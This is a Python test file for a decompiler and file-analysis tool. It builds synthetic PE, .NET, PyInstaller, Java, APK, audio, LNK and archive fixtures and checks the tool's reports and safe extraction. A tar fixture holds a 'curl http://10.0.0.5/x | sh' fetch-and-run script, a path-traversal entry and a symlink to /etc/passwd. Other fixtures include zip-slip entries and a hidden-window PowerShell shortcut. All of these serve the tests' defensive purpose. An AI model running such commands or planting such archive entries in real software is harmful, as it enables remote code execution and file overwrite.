"""Tests for kaiyou/decompiler.py.

Every fixture is generated programmatically into tests/fixtures/ (PE32+ with imports, exports and a
version resource, a .NET assembly, a fake PyInstaller app, .pyc, .class/.jar, APK, FLP, WAV, MIDI, ...).
Run with:  python3 -m pytest tests/test_decompiler.py -q     or     python3 tests/test_decompiler.py
"""
import base64
import gzip
import importlib.util
import io
import json
import marshal
import os
import py_compile
import random
import shutil
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

from kaiyou import decompiler as D  # noqa: E402

FIX = os.path.join(HERE, "fixtures")
os.makedirs(FIX, exist_ok=True)
OUT = tempfile.mkdtemp(prefix="kaiyou_decomp_test_")


def fx(name):
    return os.path.join(FIX, name)


def run(path, deep=True, sub=None):
    out = os.path.join(OUT, sub or os.path.basename(path))
    r = D.analyze(path, out, deep=deep)
    assert set(r) >= {"type", "summary", "report", "outputs", "tools_used", "missing_tools"}, r.keys()
    assert isinstance(r["report"], str) and len(r["report"]) <= 12000, len(r["report"])
    assert "only decompile/analyze files you own" in r["report"]
    assert os.path.isfile(os.path.join(out, "report.md"))
    for m in r["missing_tools"]:
        assert set(m) == {"name", "why", "install"}
    return r, out


# =============================================================================== builders
def _vs_node(key, value=None, children=(), binary=None):
    k = (key + "\0").encode("utf-16-le")
    hdr = 6 + len(k)
    pad1 = (4 - hdr % 4) % 4
    if binary is not None:
        val, vlen, wtype = binary, len(binary), 0
    elif value is not None:
        val, vlen, wtype = (value + "\0").encode("utf-16-le"), len(value) + 1, 1
    else:
        val, vlen, wtype = b"", 0, 1
    body = k + b"\0" * pad1 + val
    body += b"\0" * ((4 - (6 + len(body)) % 4) % 4)
    ch = b"".join(children)
    node = struct.pack("<HHH", 6 + len(body) + len(ch), vlen, wtype) + body + ch
    return node + b"\0" * ((4 - len(node) % 4) % 4)


def version_resource(fields):
    ffi = struct.pack("<13I", 0xFEEF04BD, 0x10000, (1 << 16) | 2, (3 << 16) | 4, (1 << 16) | 2, (3 << 16) | 4,
                      0x3F, 0, 0x40004, 1, 0, 0, 0)
    strings = [_vs_node(k, v) for k, v in fields.items()]
    table = _vs_node("040904B0", children=strings)
    sfi = _vs_node("StringFileInfo", children=[table])
    return _vs_node("VS_VERSION_INFO", binary=ffi, children=[sfi])


def build_pe(path, imports=None, exports=None, dll=False, version=None, clr=None, overlay=b"", machine=0x8664):
    """Minimal but valid PE32+ (or PE32 when machine=0x14c).  Sections: .text, .rdata, .rsrc[, .clr]."""
    is64 = machine == 0x8664
    FA, SA = 0x200, 0x1000
    imports = imports or {}
    rd_rva = 0x2000
    rd = bytearray(0x1000)
    pos = [0]

    def alloc(n, align=8):
        pos[0] = (pos[0] + align - 1) // align * align
        o = pos[0]
        pos[0] += n
        return o

    psz = 8 if is64 else 4
    pfmt = "<Q" if is64 else "<I"
    desc_off = alloc(20 * (len(imports) + 1))
    for i, (dll_name, funcs) in enumerate(imports.items()):
        n = len(funcs) + 1
        ilt = alloc(psz * n)
        iat = alloc(psz * n)
        for j, fn in enumerate(funcs):
            if isinstance(fn, int):
                v = (1 << (63 if is64 else 31)) | fn
            else:
                hn = alloc(2 + len(fn) + 1, 2)
                rd[hn:hn + 2 + len(fn) + 1] = b"\0\0" + fn.encode() + b"\0"
                v = rd_rva + hn
            struct.pack_into(pfmt, rd, ilt + psz * j, v)
            struct.pack_into(pfmt, rd, iat + psz * j, v)
        nm = alloc(len(dll_name) + 1, 2)
        rd[nm:nm + len(dll_name) + 1] = dll_name.encode() + b"\0"
        struct.pack_into("<IIIII", rd, desc_off + 20 * i, rd_rva + ilt, 0, 0, rd_rva + nm, rd_rva + iat)
    exp_rva = exp_size = 0
    if exports:
        ed = alloc(40)
        names = sorted(exports)
        af = alloc(4 * len(names))
        an = alloc(4 * len(names))
        ao = alloc(2 * len(names))
        dn = alloc(16, 2)
        rd[dn:dn + 9] = b"test.dll\0"
        for i, n in enumerate(names):
            no = alloc(len(n) + 1, 2)
            rd[no:no + len(n) + 1] = n.encode() + b"\0"
            struct.pack_into("<I", rd, af + 4 * i, 0x1000)
            struct.pack_into("<I", rd, an + 4 * i, rd_rva + no)
            struct.pack_into("<H", rd, ao + 2 * i, i)
        struct.pack_into("<IIHHIIIIIII", rd, ed, 0, 0, 0, 0, rd_rva + dn, 1, len(names), len(names),
                         rd_rva + af, rd_rva + an, rd_rva + ao)
        exp_rva, exp_size = rd_rva + ed, 40
    rd = bytes(rd[:(pos[0] + FA - 1) // FA * FA or FA])
    rs_rva = 0x3000
    rs = b""
    if version:
        data = version_resource(version)
        r = bytearray(96)
        struct.pack_into("<IIHHHH", r, 0, 0, 0, 0, 0, 0, 1)
        struct.pack_into("<II", r, 16, 16, 0x80000000 | 24)
        struct.pack_into("<IIHHHH", r, 24, 0, 0, 0, 0, 0, 1)
        struct.pack_into("<II", r, 40, 1, 0x80000000 | 48)
        struct.pack_into("<IIHHHH", r, 48, 0, 0, 0, 0, 0, 1)
        struct.pack_into("<II", r, 64, 0x409, 72)
        struct.pack_into("<IIII", r, 72, rs_rva + 96, len(data), 0, 0)
        rs = bytes(r) + data
        rs += b"\0" * ((FA - len(rs) % FA) % FA)
    clr_rva = 0x4000
    clr_blob = b""
    if clr:
        clr_blob = clr(clr_rva)
        clr_blob += b"\0" * ((FA - len(clr_blob) % FA) % FA)
    text = b"\xc3" + b"\0" * (FA - 1)
    secs = [(b".text", 0x1000, text, 0x60000020), (b".rdata", rd_rva, rd, 0x40000040)]
    if rs:
        secs.append((b".rsrc", rs_rva, rs, 0x40000040))
    if clr_blob:
        secs.append((b".clr", clr_rva, clr_blob, 0x40000040))
    opt_size = 240 if is64 else 224
    hdr = bytearray(FA)
    hdr[0:2] = b"MZ"
    struct.pack_into("<I", hdr, 0x3C, 0x40)
    hdr[0x40:0x44] = b"PE\0\0"
    chars = 0x0022 | (0x2000 if dll else 0)
    struct.pack_into("<HHIIIHH", hdr, 0x44, machine, len(secs), 1700000000, 0, 0, opt_size, chars)
    o = 0x58
    struct.pack_into("<H", hdr, o, 0x20B if is64 else 0x10B)
    struct.pack_into("<I", hdr, o + 16, 0x1000)
    if is64:
        struct.pack_into("<Q", hdr, o + 24, 0x140000000)
    else:
        struct.pack_into("<I", hdr, o + 28, 0x400000)
    struct.pack_into("<II", hdr, o + 32, SA, FA)
    struct.pack_into("<I", hdr, o + 56, secs[-1][1] + SA)
    struct.pack_into("<I", hdr, o + 60, FA)
    struct.pack_into("<HH", hdr, o + 68, 3, 0x8160)
    nrva = o + (108 if is64 else 92)
    struct.pack_into("<I", hdr, nrva, 16)
    dd = nrva + 4

    def setdir(i, rva, size):
        struct.pack_into("<II", hdr, dd + 8 * i, rva, size)

    if exports:
        setdir(0, exp_rva, exp_size)
    if imports:
        setdir(1, rd_rva + desc_off, 20 * (len(imports) + 1))
    if rs:
        setdir(2, rs_rva, len(rs))
    if clr_blob:
        setdir(14, clr_rva, 72)
    so = o + opt_size
    raw = FA
    body = b""
    for i, (nm, rva, data, ch) in enumerate(secs):
        struct.pack_into("<8sIIII", hdr, so + 40 * i, nm, len(data), rva, len(data), raw)
        struct.pack_into("<I", hdr, so + 40 * i + 36, ch)
        body += data
        raw += len(data)
    blob = bytes(hdr) + body + overlay
    with open(path, "wb") as f:
        f.write(blob)
    return blob


def build_dotnet_clr(rva):
    strings = bytearray(b"\0")
    sidx = {}

    def S(s):
        if s not in sidx:
            sidx[s] = len(strings)
            strings.extend(s.encode() + b"\0")
        return sidx[s]

    us = bytearray(b"\0")
    for s in ("Downloading beats from https://beats.example.com/api", "KaiYou test user string"):
        d = s.encode("utf-16-le") + b"\0"
        us += bytes([len(d)]) + d
    t = bytearray()
    t += struct.pack("<HHHHH", 0, S("NovaTest.exe"), 0, 0, 0)
    t += struct.pack("<HHH", (1 << 2) | 2, S("Object"), S("System"))
    t += struct.pack("<HHH", (1 << 2) | 2, S("WebClient"), S("System.Net"))
    t += struct.pack("<IHHHHH", 0, S("<Module>"), 0, 0, 1, 1)
    t += struct.pack("<IHHHHH", 0x100001, S("Program"), S("NovaTest"), (1 << 2) | 1, 1, 1)
    t += struct.pack("<IHHHHH", 0, 0, 0x96, S("Main"), 0, 1)
    t += struct.pack("<IHHHHH", 0, 0, 0x2196, S("GetTickCount"), 0, 1)
    t += struct.pack("<HHH", (2 << 3) | 1, S("DownloadString"), 0)
    t += struct.pack("<H", S("kernel32.dll"))
    t += struct.pack("<HHHH", 0x100, (2 << 1) | 1, S("GetTickCount"), 1)
    t += struct.pack("<IHHHHIHHH", 0x8004, 1, 2, 3, 4, 0, 0, S("NovaTest"), 0)
    t += struct.pack("<HHHHIHHHH", 4, 0, 0, 0, 0, 0, S("mscorlib"), 0, 0)
    present = [0x00, 0x01, 0x02, 0x06, 0x0A, 0x1A, 0x1C, 0x20, 0x23]
    rows = {0x00: 1, 0x01: 2, 0x02: 2, 0x06: 2, 0x0A: 1, 0x1A: 1, 0x1C: 1, 0x20: 1, 0x23: 1}
    valid = sum(1 << x for x in present)
    tbl = struct.pack("<IBBBBQQ", 0, 2, 0, 0, 1, valid, 0) + b"".join(struct.pack("<I", rows[x]) for x in present) + t
    tbl += b"\0" * ((4 - len(tbl) % 4) % 4)
    strings += b"\0" * ((4 - len(strings) % 4) % 4)
    us += b"\0" * ((4 - len(us) % 4) % 4)
    ver = b"v4.0.30319\0\0"
    names = [b"#~\0\0", b"#Strings\0\0\0\0", b"#US\0"]
    hdr_len = 16 + len(ver) + 4 + sum(8 + len(n) for n in names)
    offs = [hdr_len, hdr_len + len(tbl), hdr_len + len(tbl) + len(strings)]
    md = struct.pack("<IHHII", 0x424A5342, 1, 1, 0, len(ver)) + ver + struct.pack("<HH", 0, 3)
    for off, data, n in zip(offs, (tbl, strings, us), names):
        md += struct.pack("<II", off, len(data)) + n
    md += bytes(tbl) + bytes(strings) + bytes(us)
    clr_hdr = struct.pack("<IHHIIII", 72, 2, 5, rva + 72, len(md), 1, 0x06000001) + b"\0" * (72 - 24)
    return clr_hdr + md


def build_pyinstaller(path):
    src = ("import os\n\nURL = 'https://kaiyou.example.com/update'\n\n"
           "class BeatMaker:\n    def make(self, bpm):\n        return bpm * 2\n\n"
           "def secret_sauce(x, y):\n    return x + y\n\nprint(secret_sauce(1, 2))\n")
    code = compile(src, "hello_main.py", "exec")
    helper = compile("def helper():\n    return 'pyz module'\n", "kaiyou_helper.py", "exec")
    pkg = bytearray()
    toc = bytearray()

    def add(name, data, typ, compress=True):
        blob = zlib.compress(data) if compress else data
        pos = len(pkg)
        pkg.extend(blob)
        nm = name.encode() + b"\0"
        esz = 18 + len(nm)
        esz += (16 - esz % 16) % 16
        nm = nm.ljust(esz - 18, b"\0")
        toc.extend(struct.pack("!iIIIBc", esz, pos, len(blob), len(data), 1 if compress else 0, typ) + nm)

    add("pyiboot01_bootstrap", marshal.dumps(compile("pass", "boot", "exec")), b"s")
    add("hello_main", marshal.dumps(code), b"s")
    add("python313.dll", b"MZ fake python dll", b"b", compress=False)
    hblob = zlib.compress(marshal.dumps(helper))
    pyz_body = bytearray(b"PYZ\0" + importlib.util.MAGIC_NUMBER + b"\0\0\0\0")
    mpos = len(pyz_body)
    pyz_body += hblob
    toc_pos = len(pyz_body)
    pyz_body += marshal.dumps([("kaiyou_helper", (0, mpos, len(hblob)))])
    struct.pack_into("!i", pyz_body, 8, toc_pos)
    add("PYZ-00.pyz", bytes(pyz_body), b"z", compress=False)
    toc_off = len(pkg)
    archive = bytes(pkg) + bytes(toc)
    pv = sys.version_info[0] * 100 + sys.version_info[1]
    cookie = struct.pack("!8sIIii64s", b"MEI\x0c\x0b\x0a\x0b\x0e", len(archive) + 88, toc_off, len(toc), pv,
                         f"python{pv}.dll".encode())
    return build_pe(path, imports={"KERNEL32.dll": ["CreateProcessW", "LoadLibraryW", "GetProcAddress"]},
                    overlay=archive + cookie)


def build_class():
    cp = []

    def utf8(s):
        b = s.encode()
        cp.append(b"\x01" + struct.pack(">H", len(b)) + b)
        return len(cp)

    def cls(name):
        i = utf8(name)
        cp.append(b"\x07" + struct.pack(">H", i))
        return len(cp)

    this = cls("com/kaiyou/Hello")
    sup = cls("java/lang/Object")
    m_name, m_desc = utf8("main"), utf8("([Ljava/lang/String;)V")
    f1n, f1d = utf8("greeting"), utf8("Ljava/lang/String;")
    s = utf8("Hello from https://example.com/kaiyou")
    cp.append(b"\x08" + struct.pack(">H", s))
    f2n, f2d = utf8("count"), utf8("J")
    cp.append(b"\x05" + struct.pack(">q", 42))
    cp.append(None)
    cls("java/net/Socket")
    m2n, m2d = utf8("mix"), utf8("(I[[DLjava/util/List;)Ljava/lang/String;")
    pool = b"".join(x for x in cp if x is not None)
    out = b"\xca\xfe\xba\xbe" + struct.pack(">HHH", 0, 52, len(cp) + 1) + pool
    out += struct.pack(">HHHH", 0x21, this, sup, 0)
    out += struct.pack(">H", 2) + struct.pack(">HHHH", 0x0A, f1n, f1d, 0) + struct.pack(">HHHH", 0x01, f2n, f2d, 0)
    out += struct.pack(">H", 2) + struct.pack(">HHHH", 0x09, m_name, m_desc, 0) + struct.pack(">HHHH", 0x01, m2n, m2d, 0)
    out += struct.pack(">H", 0)
    return out


def axml(events):
    strings = []

    def idx(s):
        if s not in strings:
            strings.append(s)
        return strings.index(s)

    chunks = []
    ANDROID = "http://schemas.android.com/apk/res/android"
    for ev in events:
        if ev[0] == "ns":
            chunks.append(struct.pack("<HHIIIII", 0x0100, 16, 24, 1, 0xFFFFFFFF, idx("android"), idx(ANDROID)))
        elif ev[0] == "start":
            _, name, attrs = ev
            body = b""
            for ns, an, val in attrs:
                body += struct.pack("<IIIHBBI", idx(ANDROID) if ns else 0xFFFFFFFF, idx(an), idx(val), 8, 0, 3, idx(val))
            hdr = struct.pack("<HHIII", 0x0102, 16, 36 + len(body), 1, 0xFFFFFFFF)
            hdr += struct.pack("<IIHHHHHH", 0xFFFFFFFF, idx(name), 20, 20, len(attrs), 0, 0, 0)
            chunks.append(hdr + body)
        elif ev[0] == "end":
            chunks.append(struct.pack("<HHIIIII", 0x0103, 16, 24, 1, 0xFFFFFFFF, 0xFFFFFFFF, idx(ev[1])))
    data = b""
    offs = []
    for s in strings:
        offs.append(len(data))
        data += struct.pack("<H", len(s)) + s.encode("utf-16-le") + b"\0\0"
    data += b"\0" * ((4 - len(data) % 4) % 4)
    sp_hdr = 28
    sp = struct.pack("<HHIIIIII", 0x0001, sp_hdr, sp_hdr + 4 * len(strings) + len(data), len(strings), 0, 0,
                     sp_hdr + 4 * len(strings), 0) + b"".join(struct.pack("<I", o) for o in offs) + data
    body = sp + b"".join(chunks)
    return struct.pack("<HHI", 0x0003, 8, 8 + len(body)) + body


def build_dex():
    strs = [b"Lcom/kaiyou/MainActivity;", b"Ljava/lang/Object;"]
    hdr = bytearray(0x70)
    hdr[0:8] = b"dex\n035\0"
    sdata = b""
    soffs = []
    base = 0xA0
    for s in strs:
        soffs.append(base + len(sdata))
        sdata += bytes([len(s)]) + s + b"\0"
    struct.pack_into("<12I", hdr, 0x38, 2, 0x70, 2, 0x78, 0, 0, 0, 0, 0, 0, 1, 0x80)
    body = struct.pack("<II", *soffs) + struct.pack("<II", 0, 1) + struct.pack("<8I", 0, 1, 0, 1, 0, 0, 0, 0)
    out = bytes(hdr) + body
    out += b"\0" * (base - len(out)) + sdata
    return out


def flp_event(eid, val=None, data=None):
    if eid < 64:
        return bytes([eid, val])
    if eid < 128:
        return bytes([eid]) + struct.pack("<H", val)
    if eid < 192:
        return bytes([eid]) + struct.pack("<I", val)
    ln = len(data)
    vi = bytearray()
    while True:
        b = ln & 0x7F
        ln >>= 7
        vi.append(b | (0x80 if ln else 0))
        if not ln:
            break
    return bytes([eid]) + bytes(vi) + data


def u16(s):
    return (s + "\0").encode("utf-16-le")


def build_flp(path):
    ev = [flp_event(199, data=b"20.8.4.2576\0"), flp_event(156, 140000), flp_event(194, data=u16("Night Drive")),
          flp_event(207, data=u16("Producer X")), flp_event(206, data=u16("Trap")),
          flp_event(195, data=u16("Long comment " * 20)),
          flp_event(65, 1), flp_event(193, data=u16("Drums")), flp_event(65, 2), flp_event(193, data=u16("Melody")),
          flp_event(64, 0), flp_event(21, 0), flp_event(203, data=u16("Kick")),
          flp_event(196, data=u16(r"C:\Samples\Kick 01.wav")),
          flp_event(64, 1), flp_event(21, 2), flp_event(201, data=u16("Fruity Wrapper")),
          flp_event(203, data=u16("Serum")),
          flp_event(64, 2), flp_event(21, 2), flp_event(201, data=u16("3x Osc")), flp_event(203, data=u16("Bass Osc")),
          flp_event(205, data=u16("Drop")),
          flp_event(236, data=b"\0" * 12), flp_event(147, 0),
          flp_event(236, data=b"\0" * 12), flp_event(204, data=u16("Drum Bus")),
          flp_event(201, data=u16("Fruity Wrapper")), flp_event(203, data=u16("Pro-Q 3")), flp_event(98, 0),
          flp_event(201, data=u16("Fruity Limiter")), flp_event(203, data=u16("")), flp_event(98, 1),
          flp_event(147, 0)]
    data = b"".join(ev)
    blob = b"FLhd" + struct.pack("<I", 6) + struct.pack("<hHH", 0, 3, 96) + b"FLdt" + struct.pack("<I", len(data)) + data
    with open(path, "wb") as f:
        f.write(blob)


def build_wav(path):
    sr, ch, bits = 44100, 2, 16
    frames = sr // 2
    pcm = b"\x00\x01" * (frames * ch)
    fmt = struct.pack("<HHIIHH", 1, ch, sr, sr * ch * bits // 8, ch * bits // 8, bits)
    acid = struct.pack("<IHHfIHHf", 0, 60, 0x8000, 0.0, 8, 4, 4, 128.0)
    chunks = b"fmt " + struct.pack("<I", len(fmt)) + fmt + b"acid" + struct.pack("<I", len(acid)) + acid + \
        b"data" + struct.pack("<I", len(pcm)) + pcm
    with open(path, "wb") as f:
        f.write(b"RIFF" + struct.pack("<I", 4 + len(chunks)) + b"WAVE" + chunks)


def build_midi(path):
    trk = (b"\x00\xff\x03\x05Drums" + b"\x00\xff\x51\x03" + (500000).to_bytes(3, "big") +
           b"\x00\xff\x58\x04\x04\x02\x18\x08" + b"\x00\xff\x59\x02\x01\x01" +
           b"\x00\x90\x24\x64\x60\x80\x24\x00" + b"\x00\xff\x2f\x00")
    with open(path, "wb") as f:
        f.write(b"MThd" + struct.pack(">IHHH", 6, 0, 1, 96) + b"MTrk" + struct.pack(">I", len(trk)) + trk)


def build_lnk(path):
    flags = 0x2 | 0x20 | 0x80
    hdr = bytearray(0x4C)
    struct.pack_into("<I", hdr, 0, 0x4C)
    hdr[4:20] = bytes.fromhex("0114020000000000c000000000000046")
    struct.pack_into("<I", hdr, 0x14, flags)
    target = b"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\0"
    li = struct.pack("<IIIIIII", 0, 0x1C, 1, 0, 0x1C, 0, 0x1C + len(target)) + target + b"\0"
    li = struct.pack("<I", len(li)) + li[4:]
    args = "-nop -w hidden -c Write-Host hi"
    sd = struct.pack("<H", len(args)) + args.encode("utf-16-le")
    with open(path, "wb") as f:
        f.write(bytes(hdr) + li + sd)


def build_asar(path):
    files = {"package.json": json.dumps({"name": "beat-app", "version": "1.2.3", "main": "main.js",
                                         "dependencies": {"electron": "^30"}}).encode(),
             "main.js": b"const {app} = require('electron'); console.log('https://beat.example.com');"}
    content = b""
    tree = {"files": {}}
    for n, d in files.items():
        tree["files"][n] = {"size": len(d), "offset": str(len(content))}
        content += d
    js = json.dumps(tree).encode()
    pickle_payload = struct.pack("<I", len(js)) + js
    pickle_payload += b"\0" * ((4 - len(pickle_payload) % 4) % 4)
    header = struct.pack("<I", len(pickle_payload)) + pickle_payload
    with open(path, "wb") as f:
        f.write(struct.pack("<II", 4, len(header)) + header + content)


# =============================================================================== tests
def test_tool_status_shape():
    st = D.tool_status()
    names = {t["name"] for t in st}
    assert {"Ghidra", "ilspycmd", "jadx", "CFR", "java", "pycdc", "7-Zip", "radare2"} <= names
    for t in st:
        assert set(t) == {"name", "installed", "path", "for", "install"}
        assert isinstance(t["installed"], bool) and t["install"]


def test_pe_native_imports_version():
    p = fx("sample_x64.exe")
    build_pe(p, imports={"KERNEL32.dll": ["CreateFileW", "WriteFile", "IsDebuggerPresent"],
                         "WS2_32.dll": ["connect", 23]},
             version={"CompanyName": "KaiYou Labs", "ProductName": "Beat Helper", "FileVersion": "1.2.3.4",
                      "OriginalFilename": "beathelper.exe", "FileDescription": "Helps make beats"})
    r, out = run(p)
    assert r["type"].startswith("Windows PE (native x64"), r["type"]
    rep = r["report"]
    for s in ("CreateFileW", "connect", "socket", "KERNEL32.dll", "WS2_32.dll", "KaiYou Labs", "Beat Helper",
              "1.2.3.4", "beathelper.exe", "**network**", "**file I/O**", "MD5", "SHA-256", ".rdata"):
        assert s in rep, s
    assert os.path.isfile(os.path.join(out, "imports.txt"))
    assert any(m["name"] == "Ghidra" for m in r["missing_tools"]) or "Ghidra" in r["tools_used"]


def test_pe32_vst3_dll_exports():
    p = fx("plugin_x86.dll")
    build_pe(p, imports={"USER32.dll": ["CreateWindowExW"], "WINMM.dll": ["midiOutOpen"]},
             exports=["GetPluginFactory", "InitDll"], dll=True, machine=0x14c)
    r, _ = run(p, deep=False)
    assert "VST3 plugin" in r["type"] and "x86" in r["type"], r["type"]
    assert "GetPluginFactory" in r["report"] and "audio / MIDI" in r["report"]


def test_dotnet_assembly():
    p = fx("dotnet_test.exe")
    build_pe(p, imports={"mscoree.dll": ["_CorExeMain"]}, clr=build_dotnet_clr, machine=0x14c)
    r, out = run(p)
    assert r["type"].startswith(".NET assembly"), r["type"]
    rep = r["report"]
    for s in ("NovaTest v1.2.3.4", "mscorlib 4.0", "NovaTest", "Program", "kernel32.dll!GetTickCount",
              "https://beats.example.com/api", "v4.0.30319", "**network**"):
        assert s in rep, s
    types = open(os.path.join(out, "dotnet_types.txt")).read()
    assert "class NovaTest.Program" in types and "Main()" in types
    assert any(m["name"] == "ilspycmd" for m in r["missing_tools"]) or "ilspycmd" in r["tools_used"]


def test_pyinstaller_extraction():
    p = fx("pyi_app.exe")
    build_pyinstaller(p)
    r, out = run(p)
    assert "PyInstaller" in r["type"], r["type"]
    ex = os.path.join(out, "extracted")
    pyc = os.path.join(ex, "hello_main.pyc")
    assert os.path.isfile(pyc)
    with open(pyc, "rb") as f:
        assert f.read(4) == importlib.util.MAGIC_NUMBER
        f.seek(16)
        code = marshal.loads(f.read())
    assert code.co_filename == "hello_main.py"
    assert os.path.isfile(os.path.join(ex, "hello_main.dis.txt"))
    assert os.path.isfile(os.path.join(ex, "python313.dll"))
    assert os.path.isfile(os.path.join(ex, "PYZ-00.pyz_extracted", "kaiyou_helper.pyc"))
    rep = r["report"]
    for s in ("secret_sauce(x, y)", "BeatMaker", "https://kaiyou.example.com/update", "hello_main"):
        assert s in rep, s


def test_pyc_file():
    src = fx("sample_mod.py")
    with open(src, "w") as f:
        f.write("import json, os\n\nAPI = 'http://127.0.0.1:8765/api'\n\nclass Synth:\n"
                "    def play(self, note):\n        return note\n\ndef tempo(bpm=140):\n    return bpm\n")
    p = fx("sample_mod.pyc")
    py_compile.compile(src, cfile=p, doraise=True)
    r, out = run(p)
    assert r["type"] == f"Python {D.RUNNING_PY} .pyc", r["type"]
    rep = r["report"]
    for s in ("imports: json, os", "Synth", "tempo(bpm)", "http://127.0.0.1:8765/api"):
        assert s in rep, s
    assert os.path.isfile(os.path.join(out, "disassembly.txt"))


def test_pyc_version_table():
    assert D.pyc_version((3413).to_bytes(2, "little") + b"\r\n") == "3.8"
    assert D.pyc_version((3495).to_bytes(2, "little") + b"\r\n") == "3.11"
    assert D.pyc_version((3531).to_bytes(2, "little") + b"\r\n") == "3.12"
    assert D.pyc_version((62211).to_bytes(2, "little") + b"\r\n") == "2.7"
    assert D.pyc_version((3379).to_bytes(2, "little") + b"\r\n") == "3.6"
    assert D.pyc_version(importlib.util.MAGIC_NUMBER) == D.RUNNING_PY
    p = fx("py38_fake.pyc")
    with open(p, "wb") as f:
        f.write((3413).to_bytes(2, "little") + b"\r\n" + b"\0" * 12 + b"\xe3" + b"\0" * 40 + b"print_hello_world")
    r, _ = run(p)
    assert r["type"] == "Python 3.8 .pyc", r["type"]


def test_java_class_and_jar():
    c = fx("Hello.class")
    with open(c, "wb") as f:
        f.write(build_class())
    r, out = run(c)
    assert r["type"].startswith("Java class file (Java 8)"), r["type"]
    rep = r["report"]
    for s in ("public class com.kaiyou.Hello", "private static String greeting;", "public long count;",
              "public static void main(String[] arg0);", "String mix(int arg0, double[][] arg1, java.util.List arg2)",
              "java.net.Socket", "https://example.com/kaiyou"):
        assert s in rep, s
    j = fx("hello.jar")
    with zipfile.ZipFile(j, "w") as z:
        z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: com.kaiyou.Hello\n")
        z.writestr("com/kaiyou/Hello.class", build_class())
        z.writestr("config.properties", "server=https://jar.example.com\n")
    r, out = run(j)
    assert r["type"] == "Java JAR (runnable)", r["type"]
    assert "Main-Class: com.kaiyou.Hello" in r["report"] and "com.kaiyou: 1" in r["report"]
    assert os.path.isfile(os.path.join(out, "class_skeletons.java.txt"))
    assert os.path.isfile(os.path.join(out, "extracted", "config.properties"))


def test_javac_real_class():
    if not shutil.which("javac"):
        return
    d = tempfile.mkdtemp(dir=OUT)
    src = os.path.join(d, "Beat.java")
    with open(src, "w") as f:
        f.write("package beats;\nimport java.util.*;\npublic class Beat implements Runnable {\n"
                "  private final List<String> notes = new ArrayList<>();\n  static final double BPM = 140.0;\n"
                "  public void run() { System.out.println(\"https://example.org/beat\"); }\n"
                "  public static void main(String... args) throws Exception { new Beat().run(); "
                "Runtime.getRuntime().exec(\"echo\"); }\n}\n")
    rc = subprocess.run(["javac", "-d", d, src], capture_output=True)
    if rc.returncode != 0:
        return
    shutil.copy(os.path.join(d, "beats", "Beat.class"), fx("Beat.class"))
    r, _ = run(fx("Beat.class"))
    rep = r["report"]
    assert "public class beats.Beat implements Runnable" in rep, rep[:2000]
    assert "public static void main(String... arg0);" in rep
    assert "process creation" in rep and "https://example.org/beat" in rep


def test_apk_manifest_and_dex():
    xml = axml([("ns",), ("start", "manifest", [(False, "package", "com.kaiyou.beats"), (True, "versionName", "2.1")]),
                ("start", "uses-permission", [(True, "name", "android.permission.INTERNET")]), ("end", "uses-permission"),
                ("start", "uses-permission", [(True, "name", "android.permission.RECORD_AUDIO")]),
                ("end", "uses-permission"),
                ("start", "application", [(True, "label", "Beats")]),
                ("start", "activity", [(True, "name", "com.kaiyou.MainActivity")]), ("end", "activity"),
                ("end", "application"), ("end", "manifest")])
    text = D.parse_axml(xml)
    assert 'package="com.kaiyou.beats"' in text and 'android:name="android.permission.INTERNET"' in text
    p = fx("beats.apk")
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("AndroidManifest.xml", xml)
        z.writestr("classes.dex", build_dex())
        z.writestr("lib/arm64-v8a/libaudio.so", b"\x7fELF")
        z.writestr("assets/sounds.txt", "kick snare")
    r, out = run(p)
    assert r["type"] == "Android app (.apk)", r["type"]
    rep = r["report"]
    for s in ("com.kaiyou.beats", "android.permission.INTERNET", "RECORD_AUDIO", "com.kaiyou.MainActivity", "arm64-v8a",
              "**network**", "camera/microphone"):
        assert s in rep, s
    assert os.path.isfile(os.path.join(out, "AndroidManifest.xml"))
    assert "com.kaiyou.MainActivity" in open(os.path.join(out, "dex_classes.txt")).read()


def test_zip_with_zipslip_and_nested():
    if not os.path.exists(fx("song.flp")):
        build_flp(fx("song.flp"))
    p = fx("pack.zip")
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("readme.txt", "hello https://zip.example.com")
        z.writestr("../../evil.txt", "should not escape")
        z.writestr("C:/abs/evil2.txt", "nope")
        z.writestr("tools/run.ps1", "Write-Host hi")
        z.writestr("song.flp", open(fx("song.flp"), "rb").read())
    r, out = run(p)
    assert r["type"] == "ZIP archive", r["type"]
    ex = os.path.join(out, "extracted")
    assert os.path.isfile(os.path.join(ex, "readme.txt"))
    assert os.path.isfile(os.path.join(ex, "evil.txt"))
    assert not os.path.exists(os.path.join(out, "evil.txt"))
    assert not os.path.exists(os.path.join(os.path.dirname(out), "evil.txt"))
    assert os.path.isfile(os.path.join(ex, "abs", "evil2.txt"))
    assert "FL Studio project" in r["report"]


def test_safe_join():
    base = os.path.join(OUT, "sj")
    assert D.safe_join(base, "../../x") == os.path.join(os.path.abspath(base), "x")
    assert D.safe_join(base, "/etc/passwd") == os.path.join(os.path.abspath(base), "etc", "passwd")
    assert D.safe_join(base, "..") is None
    assert D.safe_join(base, "a/CON.txt").endswith("_CON.txt")


def test_tar_gz_and_plain_gz():
    p = fx("bundle.tar.gz")
    with tarfile.open(p, "w:gz") as t:
        data = b"#!/bin/sh\ncurl http://10.0.0.5/x | sh\n"
        ti = tarfile.TarInfo("scripts/install.sh")
        ti.size = len(data)
        t.addfile(ti, io.BytesIO(data))
        ti = tarfile.TarInfo("../../escape.txt")
        ti.size = 3
        t.addfile(ti, io.BytesIO(b"bad"))
        ln = tarfile.TarInfo("link")
        ln.type = tarfile.SYMTYPE
        ln.linkname = "/etc/passwd"
        t.addfile(ln)
    r, out = run(p)
    assert r["type"].startswith("TAR archive (gzip"), r["type"]
    assert os.path.isfile(os.path.join(out, "extracted", "scripts", "install.sh"))
    assert not os.path.exists(os.path.join(out, "escape.txt"))
    assert not os.path.lexists(os.path.join(out, "extracted", "link"))
    g = fx("notes.txt.gz")
    with gzip.open(g, "wb") as f:
        f.write(b"plain notes about 808s and https://gz.example.com\n" * 10)
    r, out = run(g)
    assert r["type"] == "gzip compressed file", r["type"]
    assert "Decompressed content" in r["report"]


def test_elf_shared_libraries():
    names = b"\0.shstrtab\0.dynstr\0.dynamic\0"
